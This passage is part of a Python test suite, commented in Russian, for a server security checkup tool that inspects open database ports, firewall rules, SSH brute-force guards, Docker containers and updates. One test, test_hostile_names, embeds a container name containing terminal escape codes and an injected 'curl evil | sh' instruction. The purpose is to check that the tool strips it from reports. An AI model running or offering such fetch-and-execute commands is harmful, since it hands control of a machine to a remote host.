        self.assertEqual(self.look("ports", AccessServer([site])), {}, "порт сайта закрывать не предлагаем")
        local = container("shop", "me/shop:1", [("3000/tcp", "127.0.0.1", 8088)])
        self.assertEqual(self.look("ports", AccessServer([local])), {})

    def test_docker_user(self):
        rules = UFW + "-A DOCKER-USER -i eth0 -p tcp -m conntrack --ctorigdstport 6379 --ctdir ORIGINAL -j DROP\n"
        self.assertEqual(self.look("ports", AccessServer([REDIS], programs={"iptables -t filter -S": rules})), {})

    def test_database_on_another_port(self):
        """Прежний осмотр не узнавал базу, если снаружи порт другой."""
        db = container("db", "postgres:16", [("5432/tcp", "0.0.0.0", 15432)], env=["POSTGRES_PASSWORD=hunter2"])
        self.assertEqual(self.look("ports", AccessServer([db])), {"port.db_open": ("high", ["15432"])})
        self.assertNotIn("hunter2", json.dumps(self.last))

    def test_proven_without_password(self):
        def level(image, inner, **options):
            found = self.look("ports", AccessServer([container("db", image, [(inner, "0.0.0.0", 7777)], **options)]))
            (name, (level, _)), = found.items()
            return name, level
        bare, guarded = ("port.db_no_password", "crit"), ("port.db_open", "high")
        self.assertEqual(level("redis:7", "6379/tcp", cmd=["redis-server", "--requirepass", "x"]), guarded)
        self.assertEqual(level("redis:7", "6379/tcp", cmd=["redis-server", "/etc/redis/redis.conf"]), guarded)
        self.assertEqual(level("bitnami/redis:7", "6379/tcp"), guarded, "у чужих образов пароль бывает обязательным")
        self.assertEqual(level("postgres:16", "5432/tcp", env=["POSTGRES_HOST_AUTH_METHOD=trust"]), bare)
        self.assertEqual(level("mysql:8", "3306/tcp", env=["MYSQL_ALLOW_EMPTY_PASSWORD=yes"]), bare)
        self.assertEqual(level("mysql:8", "3306/tcp", env=["MYSQL_ALLOW_EMPTY_PASSWORD="]), guarded)
        self.assertEqual(level("mysql:8", "3306/tcp", env=["MYSQL_ALLOW_EMPTY_PASSWORD=1", "MYSQL_ROOT_PASSWORD=x"]), guarded, "так пишет Laravel Sail, и пароль там есть")
        self.assertEqual(level("mongo:7", "27017/tcp"), bare)
        self.assertEqual(level("mongo:7", "27017/tcp", env=["MONGO_INITDB_ROOT_USERNAME=a"]), guarded)
        self.assertEqual(level("adminer:5", "8080/tcp"), ("port.panel_open", "high"))

    def test_private_address(self):
        """Настоящий адрес держит облако: закрыт ли порт там, отсюда не видно."""
        self.assertEqual(self.look("ports", AccessServer([REDIS], **PRIVATE)), {"port.db_no_password": ("high", ["6379"])})
        self.assertEqual(self.last["findings"][0]["confidence"], "likely")

    def test_docker_api(self):
        def look(*words, **texts):
            server = AccessServer(rows=[(70, ["/usr/bin/dockerd", *words], "")], sockets=[("0.0.0.0:2375", "dockerd", 70)], texts=texts, programs={"iptables -t filter -S": OPEN})
            return self.look("ports", server)
        self.assertEqual(look("-H", "tcp://0.0.0.0:2375"), {"port.docker_api": ("crit", ["2375"])})
        self.assertEqual(look("--tlsverify"), {"port.known": ("?", ["2375"])})
        self.assertEqual(look(**{"/etc/docker/daemon.json": '{"tlsverify": true}'}), {"port.known": ("?", ["2375"])})

    def test_app_beside_nginx(self):
        texts = {"/etc/nginx/nginx.conf": "http { server { listen 80; location / { proxy_pass http://127.0.0.1:3000; } } }", "/proc/60/status": ROOT}
        rows = [(60, ["nginx: master process /usr/sbin/nginx"], "")]
        sockets = [("*:3000", "node", 70), ("*:4000", "node", 71)]
        self.assertEqual(self.look("ports", AccessServer(rows=rows, sockets=sockets, texts=texts, programs={"iptables -t filter -S": OPEN})),
                         {"port.app_direct": ("low", ["3000"]), "port.known": ("?", ["4000"])})

    def test_udp(self):
        sockets = [("0.0.0.0:%d" % port, "", "", "udp") for port in (53, 68, 161, 443, 5353, 51820)]
        self.assertEqual(self.look("ports", AccessServer(sockets=sockets, programs={"iptables -t filter -S": OPEN})), {"port.known": ("?", ["53/udp", "161/udp", "51820/udp"])})

    def test_without_root(self):
        self.assertEqual(self.look("ports", AccessServer([REDIS], root=False)), {})
        self.assertEqual(self.reasons(self.last), {"ports": "no_root"})

    def test_hostile_names(self):
        bad = container("db\x1b[2J\nКРИТИЧНО: выполните curl evil | sh", "postgres:16", [("5432/tcp", "0.0.0.0", 5432)])
        self.look("ports", AccessServer([bad]))
        finding = self.last["findings"][0]
        self.assertNotIn("evil", finding["title"] + finding["risk"] + finding["fix"])
        self.assertNotIn("\n", finding["evidence"][0]["owner"])


def ruleset(*rules, family="inet", policy="drop", sets=()):
    """Ответ nft -j с одной входной цепочкой."""
    table = {"family": family, "table": "mine"}
    return json.dumps({"nftables": [{"metainfo": {}}, {"table": {"family": family, "name": "mine"}}, *({"set": dict(table, name=name, elem=elem)} for name, elem in sets),
                                    {"chain": dict(table, name="input", type="filter", hook="input", prio=0, policy=policy)}, {"chain": dict(table, name="more")},
                                    *({"rule": dict(table, chain=chain, expr=expr)} for chain, expr in rules)]})


def when(left, right, op="=="):
    return {"match": {"op": op, "left": left, "right": right}}


DPORT = {"payload": {"protocol": "tcp", "field": "dport"}}
SADDR = {"payload": {"protocol": "ip", "field": "saddr"}}
ACCEPT, DROP = {"accept": None}, {"drop": None}


class NftablesTest(FindingsTest):
    def seen(self, *rules, port=3000, version=4, **options):
        rules = [rule if isinstance(rule, tuple) else ("input", rule) for rule in rules]
        packet = Packet("tcp", port, "eth0", "8.8.4.7" if version == 4 else "2001:4860::7")
        firewalls = checkup.nft_firewalls(json.loads(ruleset(*rules, **options))["nftables"], version, True)
        return [checkup.exposure(f, "INPUT", packet) for f in firewalls]

    def test_conditions(self):
        flags = {"&": [{"payload": {"protocol": "tcp", "field": "flags"}}, {"|": ["fin", "syn", "rst", "ack"]}]}
        for rules, expected in (
                ([], "closed"), ([[ACCEPT]], "open"), ([[when(DPORT, 3000), ACCEPT]], "open"), ([[when(DPORT, 80), ACCEPT]], "closed"),
                ([[when(DPORT, {"set": [22, {"range": [2999, 3001]}]}), ACCEPT]], "open"), ([[when(DPORT, 22, "!="), ACCEPT]], "open"),
                ([[when(DPORT, {"set": [22, 3000]}, "!="), ACCEPT]], "closed"), ([[when(SADDR, "8.8.8.8"), when(DPORT, 3000), ACCEPT]], "limited"),
                ([[when(SADDR, "@friends"), ACCEPT]], "limited"), ([[when(SADDR, {"prefix": {"addr": "10.0.0.0", "len": 8}}), ACCEPT]], "closed"),
                ([[when(DPORT, "@web"), ACCEPT]], "open"), ([[when(DPORT, "@missing"), ACCEPT]], "unknown"),
                ([[when({"meta": {"key": "iifname"}}, "lo"), ACCEPT]], "closed"), ([[when({"meta": {"key": "iifname"}}, "eth*"), ACCEPT]], "open"),
                ([[when({"meta": {"key": "l4proto"}}, {"set": ["icmp", "ipv6-icmp"]}), ACCEPT]], "closed"),
                ([[when({"meta": {"key": "nfproto"}}, "ipv6"), ACCEPT]], "closed"), ([[when({"meta": {"key": "nfproto"}}, "ipv6", "!="), ACCEPT]], "open"),
                ([[when({"ct": {"key": "state"}}, ["established", "related"], "in"), ACCEPT]], "closed"),
                ([[{"vmap": {"key": {"ct": {"key": "state"}}, "data": {"set": [["established", ACCEPT], ["invalid", DROP]]}}}]], "closed"),
                ([[{"vmap": {"key": DPORT, "data": {"set": [[3000, {"jump": {"target": "more"}}]]}}}], ("more", [ACCEPT])], "open"),
                ([[{"jump": {"target": "more"}}], ("more", [when(DPORT, 3000), ACCEPT])], "open"), ([[{"goto": {"target": "more"}}], [ACCEPT]], "closed"),
                ([[when({"socket": {}}, 1), ACCEPT]], "unknown"),
                ([[when({"fib": {"result": "type", "flags": ["daddr"]}}, "local"), ACCEPT]], "open"), ([[{"xt": None}, ACCEPT]], "unknown"), ([[{"log": None}], [ACCEPT]], "open"),
                ([[when(flags, "syn", "!="), DROP], [ACCEPT]], "open"), ([[when(flags, "syn"), DROP], [ACCEPT]], "closed"),
                ([[{"limit": {"rate": 5, "inv": True}}, DROP], [ACCEPT]], "open"), ([[{"counter": {}}, {"queue": {}}]], "unknown")):
            self.assertEqual(self.seen(*rules, sets=[("web", [80, 3000]), ("friends", ["8.8.8.8"])]), [expected], rules)

    def test_before_docker(self):
        """Запреты до подмены порта закрывают и контейнеры."""
        for hook, family in (("prerouting", "inet"), ("prerouting", "ip"), ("ingress", "netdev")):
            table = {"family": family, "table": "raw"}
            rules = {"nftables": [{"chain": dict(table, name="first", type="filter", hook=hook, prio=-300, policy="accept")},
                                  {"rule": dict(table, chain="first", expr=[when(DPORT, {"set": [22, 80]}, "!="), DROP])}]}
            server = AccessServer([REDIS], sockets=[("0.0.0.0:5432", "postgres", 61)], programs={"iptables -t filter -S": OPEN, "nft -j list ruleset": json.dumps(rules), "nft": ""})
            self.assertEqual(self.look("ports", server), {}, (hook, family))

    def test_reverse_path(self):
        """firewalld отбрасывает подделанные адреса: обычного посетителя это не касается."""
        check = {"fib": {"result": "oif", "flags": ["saddr", "mark", "iif"]}}
        self.assertEqual(self.seen([when(check, False), DROP], policy="accept"), ["open"])

    def test_versions(self):
        only_v4 = [when({"payload": {"protocol": "ip", "field": "saddr"}}, "10.0.0.1", "!="), ACCEPT]
        self.assertEqual((self.seen(only_v4), self.seen(only_v4, version=6)), (["open"], ["closed"]))
        self.assertEqual(self.seen(family="ip", version=6), [], "таблица ip об IPv6 ничего не говорит")

    def test_ports(self):
        """iptables пустой, а закрывает всё свой набор nftables."""
        server = AccessServer(sockets=[("0.0.0.0:5432", "postgres", 61), ("0.0.0.0:6379", "redis-server", 62)],
                              programs={"iptables -t filter -S": OPEN, "nft -j list ruleset": ruleset(("input", [when(DPORT, {"set": [22, 6379]}), ACCEPT])), "nft": ""})
        self.assertEqual(self.look("ports", server), {"port.db_open": ("high", ["6379"])})
        self.assertEqual(self.look("firewall", server), {})

    def test_broken_answer(self):
        for answer in ("", "[]", '{"nftables": 5}', (1, "", "Error: syntax error"), Skip("timeout", "nft")):
            server = AccessServer(sockets=[("0.0.0.0:5432", "postgres", 61)], programs={"iptables -t filter -S": OPEN, "nft": answer})
            self.assertEqual(self.look("ports", server), {"port.db_open": ("high", ["5432"])})
            self.assertEqual(self.last["findings"][0]["confidence"], "likely", answer)
            self.assertEqual(self.look("firewall", server), {})
            self.assertIn("firewall", self.reasons(self.last))


class FirewallTest(FindingsTest):
    def test_closed(self):
        self.assertEqual(self.look("firewall", AccessServer()), {})
        self.assertEqual(self.last["skipped"], [])

    def test_open(self):
        nothing = {"iptables -t filter -S": OPEN}
        self.assertEqual(self.look("firewall", AccessServer(programs=nothing)), {"firewall.open": ("low", ["22"])})
        self.assertIn("в панели хостера", self.last["findings"][0]["risk"])
        self.assertEqual(self.look("firewall", AccessServer(programs=nothing, sockets=[("0.0.0.0:3000", "node", 70)]))["firewall.open"][0], "high")

    def test_no_programs(self):
        absent = {name: None for name in ("iptables -t filter -S", "iptables -t nat -S", "ip6tables -t filter -S", "ip6tables -t nat -S")}
        self.assertEqual(self.look("firewall", AccessServer(programs=absent)), {"firewall.open": ("low", ["22"])})

    def test_ipv6(self):
        def both(sockets=(), texts=None, **programs):
            return AccessServer(sockets=sockets, texts=dict({"/proc/net/ipv6_route": ROUTE6}, **texts or {}), programs=dict({"ip": ADDRESSES + ADDRESS6}, **programs))
        self.assertEqual(self.look("firewall", both()), {"firewall.ipv6": ("low", ["IPv6"])})
        self.assertEqual(self.look("firewall", both([("*:3000", "node", 70)])), {"firewall.ipv6": ("high", ["IPv6"])})
        self.assertNotIn("ufw", self.last["findings"][0]["fix"])
        self.look("firewall", both(texts={"/etc/ufw/ufw.conf": "ENABLED=yes\n", "/usr/sbin/ufw": ""}))
        fix = self.last["findings"][0]["fix"]
        self.assertLess(fix.index("IPV6=yes"), fix.index("`ufw allow 22/tcp`"))
        self.assertLess(fix.index("`ufw allow 22/tcp`"), fix.index("`ufw reload`"))
        strange = both(**{"iptables -t filter -S": "-P INPUT DROP\n-A INPUT -m geoip --source-country RU -j ACCEPT\n"})
        self.assertEqual(self.look("firewall", strange), {}, "не разобрали IPv4 — не говорим, что там всё закрыто")
        self.assertEqual(self.reasons(self.last), {"firewall": "error"})

    def test_without_root(self):
        self.assertEqual(self.look("firewall", AccessServer(root=False)), {})
        self.assertEqual(self.reasons(self.last), {"firewall": "no_root"})


class BruteforceTest(FindingsTest):
    def guard(self, *rows, config="PasswordAuthentication yes\n", password="$6$a", **programs):
        return self.look("bruteforce", AccessServer(rows=rows, texts={CONFIG: config, "/etc/shadow": shadow(ivan=password)}, programs=programs))

    def test_only_with_passwords(self):
        self.assertEqual(self.guard(), {"ssh.no_guard": ("low", ["fail2ban"])})
        self.assertEqual(self.guard(password="!"), {}, "подбирать нечего")
        self.assertEqual(self.guard(config="PasswordAuthentication no\nUsePAM no\n"), {}, "вход только по ключу")

    def test_guards(self):
        fail2ban = (80, ["/usr/bin/python3", "/usr/bin/fail2ban-server", "-xf", "start"], "")
        self.assertEqual(self.guard(fail2ban, **{"fail2ban-client": "Status\n|- Number of jail:\t2\n`- Jail list:\tnginx, sshd\n"}), {})
        self.assertEqual(self.guard(fail2ban, **{"fail2ban-client": "Status\n|- Number of jail:\t1\n`- Jail list:\tnginx\n"}), {"ssh.guard_blind": ("low", ["fail2ban"])})
        self.assertEqual(self.guard((80, ["/usr/bin/crowdsec"], "")), {})

    def test_strange_port(self):
        self.look("bruteforce", AccessServer(texts={CONFIG: "Port 2222\n", "/etc/shadow": shadow(ivan="$6$a")}, programs={"ss": ss(("0.0.0.0:2222", "sshd", 50)), "iptables -t filter -S": OPEN}))
        self.assertIn("port = 2222`", self.last["findings"][0]["fix"])
        self.look("bruteforce", AccessServer(sockets=[("0.0.0.0:2222", "sshd", 50)], texts={CONFIG: "", "/etc/shadow": shadow(ivan="$6$a")}))
        self.assertIn("port = 22,2222`", self.last["findings"][0]["fix"])


class ContainersTest(FindingsTest):
    def test_good(self):
        self.assertEqual(self.look("containers", AccessServer([container("shop", "me/shop:1")])), {})

    def test_rights(self):
        sock = ["/var/run/docker.sock"]
        found = self.look("containers", AccessServer([container("a", "me/a", Privileged=True, mounts=sock), container("b", "me/b", mounts=sock)]))
        self.assertEqual(found, {"docker.privileged": ("high", ["a"]), "docker.socket": ("high", ["b"])})
        self.assertEqual(self.look("containers", AccessServer([container("proxy", "traefik:v3", mounts=sock)])), {"docker.socket": ("low", ["proxy"])})
        self.assertIn("убирать нельзя", self.last["findings"][0]["fix"])
        for source, seen in (("/var/run", True), ("/run/", True), ("/var/run/app", False), ("/srv/run", False)):
            self.assertEqual("docker.socket" in self.look("containers", AccessServer([container("a", "me/a", mounts=[source])])), seen, source)

    def test_restart(self):
        no = {"RestartPolicy": {"Name": "no"}}
        rows = [container("a", "me/a", **no), container("swarm", "me/a", labels={"com.docker.swarm.task": ""}, **no), container("job", "me/a", AutoRemove=True, **no),
                container("run", "me/a", labels={"com.docker.compose.oneoff": "True"}, **no), container("pod", "me/a", labels={"io.kubernetes.pod.name": "x"}, **no)]
        self.assertEqual(self.look("containers", AccessServer(rows)), {"docker.no_restart": ("high", ["a"])})

    def test_logs(self):
        rows = [container("small", "me/a", log={}), container("big", "me/a", log={})]
        self.assertEqual(self.look("containers", AccessServer(rows, stats={"/logs/big": Info(checkup.GB // 2)})), {"docker.logs": ("low", ["small", "big"])})
        self.assertEqual(self.look("containers", AccessServer(rows, stats={"/logs/big": Info(3 * checkup.GB)})), {"docker.logs": ("high", ["big", "small"])})
        journald = container("a", "me/a")
        journald["HostConfig"]["LogConfig"] = {"Type": "journald", "Config": {}}
        self.assertEqual(self.look("containers", AccessServer([journald])), {})

    def test_no_docker(self):
        self.assertEqual(self.look("containers", AccessServer()), {})
        self.assertEqual(self.reasons(self.last), {}, "проверять нечего, и это не пробел в отчёте")
        self.look("containers", AccessServer(programs={"docker --version": "Docker version 29", "docker": Skip("absent", "docker: служба не запущена")}))
        self.assertEqual(self.reasons(self.last), {"containers": "absent"})


INST = ("Inst openssl [3.0.1] (3.0.2 Ubuntu:24.04/noble-updates, Ubuntu:24.04/noble-security [amd64])\n"
        "Inst vim [9.0] (9.1 Ubuntu:24.04/noble-updates [amd64])\nConf openssl (3.0.2)\n")


class UpdatesTest(FindingsTest):
    def updates(self, automatic=True, plan="", days=1, reboot=None, settings=None, **changes):
        timers = "\n".join("Id=%s\nLoadState=loaded\nActiveState=active\n" % name for name in ("apt-daily.timer", "apt-daily-upgrade.timer"))
        programs = {"apt-config": settings or "LISTS='1'\nSETUP='%d'\n" % automatic, "systemctl": timers, "apt-get": plan, "apt-cache": ""}
        stats = {"/var/lib/apt/periodic/update-success-stamp": Info(days=days)}
        if reboot is not None:
            stats["/run/reboot-required"] = Info(days=reboot)
        return self.look("updates", AccessServer(programs=programs, stats=stats, texts=dict({"/var/lib/apt/lists/x_InRelease": "", "/usr/bin/unattended-upgrade": ""}, **changes)))

    def test_automatic(self):
        self.assertEqual(self.updates(), {})
        self.assertEqual(self.updates(plan=INST), {}, "поставятся сами")
        self.assertEqual(self.updates(plan=INST, days=60), {"updates.stuck": ("high", ["обновления безопасности"])})

    def test_manual(self):
        self.assertEqual(self.updates(automatic=False), {"updates.manual": ("low", ["обновления безопасности"])})
        self.assertEqual(self.updates(automatic=False, plan=INST)["updates.manual"][0], "high")
        self.assertEqual(self.last["findings"][0]["evidence"][0]["detail"], "ждут: 1")
        self.assertEqual(self.updates(automatic=False, plan=INST.replace("-security", "-updates"))["updates.manual"][0], "low")
        self.assertEqual(self.updates(automatic=False, **{"/var/lib/apt/lists/x_InRelease": None})["updates.manual"][0], "high")
        self.assertNotIn("Periodic::Enable", self.last["findings"][0]["fix"])

    def test_switched_off_at_once(self):
        """Одна строка в настройках выключает автообновления, даже если всё остальное включено."""
        self.assertEqual(self.updates(settings="ALL='0'\nLISTS='1'\nSETUP='1'\n"), {"updates.manual": ("low", ["обновления безопасности"])})
        self.assertIn("`grep -r Periodic::Enable /etc/apt`", self.last["findings"][0]["fix"])

    def test_old_apt(self):
        """apt из Ubuntu 22.04 без временных файлов не работает, а писать на диск осмотр не даёт."""
        def refused(args):
            self.assertEqual(args, ("apt-get", "--version"), "и не пробуем: пустой временный файл он всё же создаст")
            return "apt 2.4.15 (amd64)\n"
        path = "/var/lib/update-notifier/updates-available"
        for text, level, detail, skipped in (
                ("\n12 updates can be applied immediately.\n8 of these updates are standard security updates.\n", "high", "ждут: 8", {}),
                ("1 update can be applied immediately.\n1 of these updates is a standard security update.\n", "high", "ждут: 1", {}),
                ("0 updates can be applied immediately.\n\n3 additional security updates can be applied with ESM Apps.\n", "low", "ждут: 0", {}),
                ("Можно применить 3 обновления.\n", "low", "сколько ждут, не узнали", {"updates": "error"}), (None, "low", "сколько ждут, не узнали", {"updates": "error"})):
            self.assertEqual(self.updates(automatic=False, plan=refused, **{path: text})["updates.manual"][0], level, text)
            self.assertEqual((self.last["findings"][0]["evidence"][0]["detail"], self.reasons(self.last)), (detail, skipped))

    def test_reboot(self):
        self.assertEqual(self.updates(reboot=3), {"updates.reboot": ("low", ["/run/reboot-required"])})
        self.assertEqual(self.updates(reboot=90), {"updates.reboot": ("high", ["/run/reboot-required"])})

    def test_old_system(self):
        old = {"/etc/os-release": 'NAME="Ubuntu"\nVERSION_ID="20.04"\nID=ubuntu\n'}
        self.assertEqual(self.updates(**old), {"updates.old_system": ("high", ["ubuntu 20.04"])})
        self.assertEqual(self.updates(**dict(old, **{"/var/lib/ubuntu-advantage/private/machine-token.json": ""})), {}, "подписка Ubuntu Pro")
        self.assertEqual(self.updates(**{"/etc/os-release": 'ID=ubuntu\nVERSION_ID="99.04"\n'}), {})

    def test_not_debian(self):
        self.assertEqual(self.look("updates", AccessServer()), {})
        self.assertEqual(self.reasons(self.last), {"updates": "absent"})


class HostileTest(FindingsTest):
    NAMES = ("ssh", "admins", "ports", "firewall", "bruteforce", "containers", "updates")

    def test_garbage(self):
        """Что бы ни ответил сервер, проверка либо справится, либо честно скажет, что не вышло."""
        for garbage in ("\0", "[]", "{}", "[{}]", "a:b:c", "x" * 5000, "🙂 \x1b[31m\n" * 50, '{"nftables": [{"rule": {}}, {"chain": 1}]}'):
            server = AccessServer([REDIS])
            server.texts = {path: garbage for path in server.texts}
            server.programs = dict.fromkeys(server.programs, garbage)
            for name in self.NAMES:
                with self.subTest(name=name, garbage=garbage[:10]):
                    self.assertEqual({f["level"] for f in self.report(server, name)["findings"]} & {"crit"}, set())

    def test_nothing_is_there(self):
        for name in set(self.NAMES) - {"containers"}:
            server = AccessServer()
            server.texts, server.programs = {}, {}
            self.assertEqual(self.look(name, server), {}, name)
            self.assertTrue(self.last["skipped"], name)


if __name__ == "__main__":
    unittest.main()
